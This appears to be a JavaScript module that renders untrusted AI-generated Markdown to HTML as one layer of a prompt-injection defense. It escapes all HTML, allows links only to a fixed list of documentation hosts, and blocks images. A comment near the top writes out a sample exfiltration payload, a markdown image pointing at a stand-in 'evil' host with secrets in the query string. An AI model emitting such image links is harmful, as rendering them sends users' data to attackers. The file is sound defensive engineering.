// Layer 3 of the prompt-injection defense: the answer renderer.
// Model output is treated as untrusted. This is a deliberately small Markdown
// subset renderer that escapes ALL HTML first and then adds back only:
// paragraphs, headings, lists, code blocks, inline code, bold/italic, links to
// an allowlist of documentation hosts, and citation chips.
//
// Images are never rendered (a markdown image is the classic zero-click
// exfiltration channel: ![](https://evil/?q=<secrets>) leaks on render).
// Links to any other host are shown as plain text, not as <a>.

export const ALLOWED_LINKS = [
  (u) => u.hostname === "flask.palletsprojects.com",
  (u) => u.hostname === "werkzeug.palletsprojects.com",
  (u) => u.hostname === "jinja.palletsprojects.com",
  (u) => u.hostname === "docs.python.org",
  (u) => u.hostname === "github.com" && /^\/pallets\//.test(u.pathname),
];

const CITE = /\[\[cite:(\d{1,2})\]\]/g;

export function escapeHtml(s) {
  return s
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function unescapeHtml(s) {
  return s
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&quot;/g, '"')
    .replace(/&#39;/g, "'")
    .replace(/&amp;/g, "&");
}

/** @returns {URL|null} the URL if it is https and allowlisted */
export function safeLink(raw) {
  let u;
  try {
    u = new URL(raw);
  } catch {
    return null;
  }
  if (u.protocol !== "https:" || u.username || u.password) return null;
  return ALLOWED_LINKS.some((ok) => ok(u)) ? u : null;
}

function hostOf(raw) {
  try {
    return new URL(raw).hostname || "invalid URL";
  } catch {
    return "invalid URL";
  }
}

// `s` is already HTML-escaped.
function inline(s, stats) {
  const codes = [];
  s = s.replace(/`([^`\n]+)`/g, (_, c) => {
    codes.push(c);
    return `\u0000${codes.length - 1}\u0000`;
  });
  // images: never rendered
  s = s.replace(/!\[([^\]\n]*)\]\(([^)\s]*)[^)]*\)/g, (_, alt, url) => {
    stats.imagesBlocked++;
    return `<span class="blocked" title="Image blocked: ${escapeHtml(hostOf(unescapeHtml(url)))}">[image removed${alt ? `: ${alt}` : ""}]</span>`;
  });
  // links: allowlisted hosts only
  s = s.replace(/\[([^\]\n]+)\]\(([^)\s]+)[^)]*\)/g, (_, text, url) => {
    const u = safeLink(unescapeHtml(url));
    if (u) return `<a href="${escapeHtml(u.href)}" target="_blank" rel="noopener noreferrer nofollow">${text}</a>`;
    stats.linksBlocked++;
    return `${text} <span class="blocked" title="Link blocked">[link removed: ${escapeHtml(hostOf(unescapeHtml(url)))}]</span>`;
  });
  s = s.replace(/\*\*([^*\n]+)\*\*/g, "<strong>$1</strong>");
  s = s.replace(/(^|[^*\w])\*([^*\n]+)\*(?!\w)/g, "$1<em>$2</em>");
  s = s.replace(CITE, (_, n) => `<button class="cite" data-n="${n}" type="button">${n}</button>`);
  s = s.replace(/\u0000(\d+)\u0000/g, (_, i) => `<code>${codes[+i]}</code>`);
  return s;
}

/**
 * Render untrusted model Markdown to safe HTML.
 * @param {string} md
 * @returns {{html: string, stats: {imagesBlocked: number, linksBlocked: number}}}
 */
export function renderAnswer(md) {
  const stats = { imagesBlocked: 0, linksBlocked: 0 };
  // Strip control / zero-width characters the model may have copied.
  md = md.replace(/[\u0000​-‏‪-‮⁠-⁤﻿]/g, "");
  const lines = md.replace(/\r\n/g, "\n").split("\n");
  const out = [];
  let para = [];
  let list = null; // "ul" | "ol"

  const flushPara = () => {
    if (para.length) out.push(`<p>${inline(escapeHtml(para.join("\n")), stats).replace(/\n/g, "<br>")}</p>`);
    para = [];
  };
  const closeList = () => {
    if (list) out.push(`</${list}>`);
    list = null;
  };

  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    const fence = /^\s*```\s*([\w+-]*)\s*$/.exec(line);
    if (fence) {
      flushPara();
      closeList();
      const body = [];
      i++;
      while (i < lines.length && !/^\s*```\s*$/.test(lines[i])) body.push(lines[i++]);
      const lang = fence[1] ? ` data-lang="${escapeHtml(fence[1])}"` : "";
      // Citation markers inside code are kept as chips after the block.
      const text = body.join("\n");
      const cites = [...text.matchAll(CITE)].map((m) => m[1]);
      out.push(`<pre${lang}><code>${escapeHtml(text.replace(CITE, ""))}</code></pre>`);
      if (cites.length) out.push(`<p>${cites.map((n) => `<button class="cite" data-n="${n}" type="button">${n}</button>`).join("")}</p>`);
      continue;
    }
    const h = /^(#{1,4})\s+(.*)$/.exec(line);
    const li = /^\s*([-*]|\d+[.)])\s+(.*)$/.exec(line);
    if (h) {
      flushPara();
      closeList();
      const lvl = Math.min(6, h[1].length + 2); // keep headings small inside chat
      out.push(`<h${lvl}>${inline(escapeHtml(h[2]), stats)}</h${lvl}>`);
    } else if (li) {
      flushPara();
      const kind = /\d/.test(li[1]) ? "ol" : "ul";
      if (list !== kind) {
        closeList();
        out.push(`<${kind}>`);
        list = kind;
      }
      out.push(`<li>${inline(escapeHtml(li[2]), stats)}</li>`);
    } else if (!line.trim()) {
      flushPara();
      closeList();
    } else {
      closeList();
      para.push(line);
    }
  }
  flushPara();
  closeList();
  return { html: out.join("\n"), stats };
}
